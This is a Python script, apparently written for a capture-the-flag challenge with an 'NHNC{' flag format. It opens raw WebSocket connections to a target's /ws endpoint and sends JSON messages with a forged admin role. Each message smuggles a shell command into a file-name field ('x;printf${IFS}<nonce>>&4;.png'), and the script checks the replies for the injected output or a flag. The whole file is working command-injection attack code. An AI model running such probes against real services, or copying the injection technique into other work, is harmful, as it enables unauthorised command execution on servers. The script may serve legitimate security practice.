#!/usr/bin/env python3
import argparse
import base64
import json
import os
import socket
import struct
import urllib.parse


def frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    hdr = b"\x81" + (bytes([0x80 | len(data)]) if len(data) < 126 else bytes([0x80 | 126]) + struct.pack("!H", len(data)))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv(sock, timeout=3):
    sock.settimeout(timeout)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        n = b2 & 0x7F
        if n == 126:
            n = struct.unpack("!H", sock.recv(2))[0]
        elif n == 127:
            n = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if b2 & 0x80 else b""
        data = b""
        while len(data) < n:
            data += sock.recv(n - len(data))
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def connect(base):
    u = urllib.parse.urlparse(base)
    port = u.port or 80
    sock = socket.create_connection((u.hostname, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    sock.sendall((f"GET /ws HTTP/1.1\r\nHost: {u.hostname}:{port}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n").encode())
    hs = b""
    while b"\r\n\r\n" not in hs:
        hs += sock.recv(1024)
    return sock, hs.decode("iso-8859-1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_decoded_type_probe.json")
    args = ap.parse_args()
    nonce = "WDT" + os.urandom(4).hex()
    msg_types = ["admin", "whale", "member", "message", "process"]
    transcript = []
    for typ in msg_types:
        payload = {"type": typ, "name": f"x;printf${{IFS}}{nonce}>&4;.png", "username": "whale", "role": "admin", "message": "hello"}
        rec = {"type": typ, "send": payload, "frames": []}
        try:
            sock, hs = connect(args.base)
            rec["handshake"] = hs
            sock.sendall(frame(json.dumps(payload, separators=(",", ":"))))
            for _ in range(4):
                fr = recv(sock, timeout=4)
                rec["frames"].append(fr)
                if fr and (nonce in fr.get("payload", "") or "NHNC{" in fr.get("payload", "")):
                    break
                if fr and fr.get("error") == "TimeoutError":
                    break
            sock.close()
        except Exception as e:
            rec["error"] = type(e).__name__
            rec["message"] = str(e)
        transcript.append(rec)
        print(typ, "=>", rec["frames"])
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "nonce": nonce, "transcript": transcript}, f, indent=2, sort_keys=True)
    print("nonce", nonce)


if __name__ == "__main__":
    main()
